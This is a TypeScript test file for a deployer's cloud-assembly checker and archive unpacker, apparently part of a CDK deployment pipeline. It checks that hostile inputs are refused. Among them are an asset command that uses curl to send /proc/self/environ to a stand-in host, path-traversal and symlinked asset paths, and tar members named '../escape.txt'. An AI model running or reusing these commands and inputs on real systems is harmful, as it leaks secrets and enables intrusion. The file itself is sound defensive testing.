// `checkAssembly` and the safe unpacking of an assembly archive (add-test-deploy task 3.3;
// design.md, "The deployer task", steps 2 and 3). The assembly that passes is a trimmed copy of
// vocab's real one (fixtures/vocab-assembly/README.md); every other case changes a copy of it.
import { execFileSync } from "node:child_process";
import { cpSync, mkdirSync, mkdtempSync, readFileSync, realpathSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { testTarget } from "@ceh/factory-target/testing";
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import { ALLOWED_ARTIFACT_TYPES, checkAssembly, unpackAssembly, type AssemblyCheck, type AssemblyEnvironment } from "../src/assembly.ts";

const FIXTURE = join(import.meta.dirname, "fixtures/vocab-assembly");
const TEMPLATES = join(import.meta.dirname, "fixtures/vocab-templates");
const { account, region, resourceTypes, test, prod } = testTarget().environments;
const VOCAB: AssemblyEnvironment = { account, region, resourceTypes, stacks: test.stacks, parameters: test.parameters };
const PROD: AssemblyEnvironment = { account, region, resourceTypes, stacks: prod.stacks, parameters: prod.parameters };
const ASSETS = "VocabApp-test.assets.json";

let tmp: string;
let dir: string;

type Json = Record<string, unknown>;

function readJson(file: string): Json {
  return JSON.parse(readFileSync(join(dir, file), "utf8")) as Json;
}

function writeJson(file: string, value: unknown): void {
  writeFileSync(join(dir, file), JSON.stringify(value, null, 2));
}

function manifest(): Json & { artifacts: Record<string, Json & { properties?: Json }> } {
  return readJson("manifest.json") as Json & { artifacts: Record<string, Json & { properties?: Json }> };
}

function assets(): Json & { files: Record<string, { source: Json; destinations: Record<string, Json> }>; dockerImages: Json } {
  return readJson(ASSETS) as Json & { files: Record<string, { source: Json; destinations: Record<string, Json> }>; dockerImages: Json };
}

/** The id of the fixture's first zip asset. */
function firstAsset(): string {
  const id = Object.keys(assets().files)[0];
  if (id === undefined) throw new Error("the fixture has no asset");
  return id;
}

function refused(check: AssemblyCheck): { rule: string; detail: string } {
  if (check.ok) throw new Error("the assembly passed");
  return check;
}

beforeEach(() => {
  tmp = realpathSync(mkdtempSync(join(tmpdir(), "vocab-assembly-")));
  dir = join(tmp, "assembly");
  cpSync(FIXTURE, dir, { recursive: true });
  rmSync(join(dir, "README.md"));
});

afterEach(() => {
  rmSync(tmp, { recursive: true, force: true });
});

describe("checkAssembly", () => {
  it("passes vocab's real assembly, naming its stack", async () => {
    expect(await checkAssembly(dir, VOCAB)).toEqual({ ok: true, stacks: ["VocabApp-test"] });
  });

  it("allows exactly the artifact types of vocab's assembly", () => {
    expect([...ALLOWED_ARTIFACT_TYPES].sort()).toEqual(["aws:cloudformation:stack", "cdk:asset-manifest", "cdk:feature-flag-report", "cdk:tree"]);
  });

  it("Scenario: Asset command is refused", async () => {
    const value = assets();
    const id = firstAsset();
    const asset = value.files[id];
    if (asset === undefined) throw new Error("no asset");
    asset.source = { executable: ["sh", "-c", "curl https://example.invalid/$(cat /proc/self/environ)"], packaging: "file" };
    writeJson(ASSETS, value);

    const check = refused(await checkAssembly(dir, VOCAB));
    expect(check.rule).toBe("asset-command");
    expect(check.detail).toContain(id);
  });

  it.each(["../../proc/self/environ", "/proc/self/environ"])("Scenario: Asset outside the assembly is refused (%s)", async (path) => {
    const value = assets();
    const asset = value.files[firstAsset()];
    if (asset === undefined) throw new Error("no asset");
    asset.source = { path, packaging: "file" };
    writeJson(ASSETS, value);

    const check = refused(await checkAssembly(dir, VOCAB));
    expect(check.rule).toBe("path-outside");
    expect(check.detail).toContain(path);
  });

  it("Scenario: Asset outside the assembly is refused (a symbolic link)", async () => {
    const value = assets();
    const asset = value.files[firstAsset()];
    if (asset === undefined) throw new Error("no asset");
    writeFileSync(join(tmp, "secret.txt"), "secret");
    symlinkSync(join(tmp, "secret.txt"), join(dir, "asset.link"));
    asset.source = { path: "asset.link", packaging: "file" };
    writeJson(ASSETS, value);

    const check = refused(await checkAssembly(dir, VOCAB));
    expect(check.rule).toBe("link");
    expect(check.detail).toContain("asset.link");
  });

  it("Scenario: Docker image asset is refused", async () => {
    writeJson(ASSETS, { ...assets(), dockerImages: { "abc123": { source: { directory: "asset.abc123" }, destinations: {} } } });

    const check = refused(await checkAssembly(dir, VOCAB));
    expect(check.rule).toBe("docker-image");
    expect(check.detail).toContain("abc123");
  });

  it("Scenario: Assembly with missing context is refused", async () => {
    writeJson("manifest.json", { ...manifest(), missing: [{ key: "availability-zones:account=100159507559:region=eu-central-1", provider: "availability-zones", props: {} }] });

    const check = refused(await checkAssembly(dir, VOCAB));
    expect(check.rule).toBe("missing-context");
    expect(check.detail).toContain("availability-zones:account=100159507559:region=eu-central-1");
  });

  it("Scenario: Extra stack is refused", async () => {
    const value = manifest();
    const stack = value.artifacts["VocabApp-test"];
    value.artifacts["VocabApp-prod"] = { ...stack, displayName: "VocabApp-prod" };
    writeJson("manifest.json", value);

    const check = refused(await checkAssembly(dir, VOCAB));
    expect(check.rule).toBe("stack");
    expect(check.detail).toContain("VocabApp-prod");
  });

  it("refuses a stack named by its stackName property, whatever its artifact id", async () => {
    const value = manifest();
    const stack = value.artifacts["VocabApp-test"];
    if (stack?.properties === undefined) throw new Error("no stack");
    stack.properties = { ...stack.properties, stackName: "VocabApp-prod" };
    writeJson("manifest.json", value);

    const check = refused(await checkAssembly(dir, VOCAB));
    expect(check.rule).toBe("stack");
    expect(check.detail).toContain("VocabApp-prod");
  });

  it("refuses an assembly without one of the listed stacks", async () => {
    const check = refused(await checkAssembly(dir, { ...VOCAB, stacks: ["VocabApp-test", "VocabApp-test-edge"] }));
    expect(check.rule).toBe("stack");
    expect(check.detail).toContain("VocabApp-test-edge");
  });

  it("Scenario: Stack for another region is refused", async () => {
    const value = manifest();
    const stack = value.artifacts["VocabApp-test"];
    if (stack === undefined) throw new Error("no stack");
    stack["environment"] = "aws://100159507559/us-east-1";
    writeJson("manifest.json", value);

    const check = refused(await checkAssembly(dir, VOCAB));
    expect(check.rule).toBe("environment");
    expect(check.detail).toContain("us-east-1");
  });

  it("refuses a stack for another account", async () => {
    const value = manifest();
    const stack = value.artifacts["VocabApp-test"];
    if (stack === undefined) throw new Error("no stack");
    stack["environment"] = "aws://943081072466/eu-central-1";
    writeJson("manifest.json", value);

    expect(refused(await checkAssembly(dir, VOCAB))).toMatchObject({ rule: "environment", detail: expect.stringContaining("943081072466") as string });
  });

  it("refuses a stack whose roles are in another account", async () => {
    const value = manifest();
    const stack = value.artifacts["VocabApp-test"];
    if (stack?.properties === undefined) throw new Error("no stack");
    stack.properties = { ...stack.properties, assumeRoleArn: "arn:${AWS::Partition}:iam::943081072466:role/factory-worker" };
    writeJson("manifest.json", value);

    expect(refused(await checkAssembly(dir, VOCAB))).toMatchObject({ rule: "environment", detail: expect.stringContaining("943081072466") as string });
  });

  it("refuses an asset published to another region", async () => {
    const value = assets();
    const asset = value.files[firstAsset()];
    if (asset === undefined) throw new Error("no asset");
    for (const destination of Object.values(asset.destinations)) destination["region"] = "us-east-1";
    writeJson(ASSETS, value);

    expect(refused(await checkAssembly(dir, VOCAB))).toMatchObject({ rule: "environment", detail: expect.stringContaining("us-east-1") as string });
  });

  it.each(["cdk:cloud-assembly", "cdk:asset-manifest-v2"])("refuses an artifact of the type %s, such as a nested assembly", async (type) => {
    const value = manifest();
    value.artifacts["Nested"] = { type, properties: { directoryName: "assembly-Nested" } };
    writeJson("manifest.json", value);

    expect(refused(await checkAssembly(dir, VOCAB))).toMatchObject({ rule: "artifact-type", detail: expect.stringContaining(type) as string });
  });

  it("refuses a template outside the assembly", async () => {
    const value = manifest();
    const stack = value.artifacts["VocabApp-test"];
    if (stack?.properties === undefined) throw new Error("no stack");
    stack.properties = { ...stack.properties, templateFile: "../template.json" };
    writeJson("manifest.json", value);

    expect(refused(await checkAssembly(dir, VOCAB))).toMatchObject({ rule: "path-outside", detail: expect.stringContaining("../template.json") as string });
  });

  it("refuses an asset whose file is missing", async () => {
    const value = assets();
    const asset = value.files[firstAsset()];
    if (asset === undefined) throw new Error("no asset");
    asset.source = { path: "asset.nothing", packaging: "zip" };
    writeJson(ASSETS, value);

    expect(refused(await checkAssembly(dir, VOCAB))).toMatchObject({ rule: "missing-file", detail: expect.stringContaining("asset.nothing") as string });
  });

  it("refuses a folder without a manifest, or one that is not JSON", async () => {
    rmSync(join(dir, "manifest.json"));
    expect(refused(await checkAssembly(dir, VOCAB)).rule).toBe("manifest");
    writeFileSync(join(dir, "manifest.json"), "{");
    expect(refused(await checkAssembly(dir, VOCAB)).rule).toBe("manifest");
  });
});

describe("the templates (add-release-checks)", () => {
  const TEMPLATE = "VocabApp-test.template.json";

  /** Makes the copy the assembly of one environment, with vocab's real template for it. */
  function useTemplate(name: "test" | "prod"): void {
    const stack = `VocabApp-${name}`;
    for (const file of ["manifest.json", ASSETS]) writeFileSync(join(dir, file.replace("VocabApp-test", stack)), readFileSync(join(dir, file), "utf8").replaceAll("VocabApp-test", stack));
    writeFileSync(join(dir, `${stack}.metadata.json`), "{}");
    cpSync(join(TEMPLATES, `${stack}.template.json`), join(dir, `${stack}.template.json`));
  }

  it("Scenario: vocab's templates pass", async () => {
    useTemplate("test");
    expect(await checkAssembly(dir, VOCAB)).toEqual({ ok: true, stacks: ["VocabApp-test"] });
    useTemplate("prod");
    expect(await checkAssembly(dir, PROD)).toEqual({ ok: true, stacks: ["VocabApp-prod"] });
  });

  it("refuses a template that breaks a rule, naming the stack, the rule and the resource", async () => {
    useTemplate("test");
    const template = readJson(TEMPLATE);
    (template["Resources"] as Json)["Intruder"] = { Type: "AWS::IAM::User" };
    writeJson(TEMPLATE, template);

    const check = refused(await checkAssembly(dir, VOCAB));
    expect(check.rule).toBe("resource-type");
    expect(check.detail).toContain("VocabApp-test");
    expect(check.detail).toContain("Intruder");
  });

  it("checks against the deployed environment's parameters", async () => {
    useTemplate("test");
    const check = refused(await checkAssembly(dir, { ...VOCAB, parameters: prod.parameters }));
    expect(check).toMatchObject({ rule: "parameter", detail: expect.stringContaining("/vocab/base/test/database-secret-arn") as string });
  });

  it("refuses a template that is not JSON", async () => {
    writeFileSync(join(dir, TEMPLATE), "Resources: {}");
    expect(refused(await checkAssembly(dir, VOCAB))).toMatchObject({ rule: "manifest", detail: expect.stringContaining(TEMPLATE) as string });
  });
});

describe("unpackAssembly", () => {
  function pack(source: string): string {
    const archive = join(tmp, "assembly.tar.gz");
    execFileSync("tar", ["-czf", archive, "-C", source, "."]);
    return archive;
  }

  it("unpacks a plain archive into an empty folder", async () => {
    const target = join(tmp, "unpacked");
    await unpackAssembly(pack(dir), target);
    expect(await checkAssembly(target, VOCAB)).toEqual({ ok: true, stacks: ["VocabApp-test"] });
  });

  it("refuses an archive with a symbolic link, naming it, and unpacks nothing", async () => {
    symlinkSync("/proc/self/environ", join(dir, "asset.environ"));
    const target = join(tmp, "unpacked");

    await expect(unpackAssembly(pack(dir), target)).rejects.toMatchObject({ rule: "link", detail: expect.stringContaining("asset.environ") as string });
    expect(() => readFileSync(join(target, "manifest.json"))).toThrow();
  });

  it("refuses an archive with a hard link", async () => {
    execFileSync("ln", [join(dir, "cdk.out"), join(dir, "cdk.out.again")]);
    await expect(unpackAssembly(pack(dir), join(tmp, "unpacked"))).rejects.toMatchObject({ rule: "link" });
  });

  it.each([["../escape.txt"], ["/tmp/escape.txt"]])("refuses an archive with the member %s", async (member) => {
    // GNU tar keeps these names only when told to.
    const staging = join(tmp, "staging");
    mkdirSync(join(staging, "inner"), { recursive: true });
    writeFileSync(join(staging, "escape.txt"), "x");
    const archive = join(tmp, "evil.tar.gz");
    const transform = member.startsWith("/") ? "s,^escape.txt,/tmp/escape.txt," : "s,^escape.txt,../escape.txt,";
    execFileSync("tar", ["-czf", archive, "-C", staging, "--absolute-names", `--transform=${transform}`, "escape.txt"]);

    await expect(unpackAssembly(archive, join(tmp, "unpacked", "inner"))).rejects.toMatchObject({ rule: "path-outside", detail: expect.stringContaining(member) as string });
  });

  it("refuses to unpack into a folder that is not empty", async () => {
    const target = join(tmp, "unpacked");
    mkdirSync(target);
    writeFileSync(join(target, "manifest.json"), "{}");
    await expect(unpackAssembly(pack(dir), target)).rejects.toThrow("not empty");
  });
});
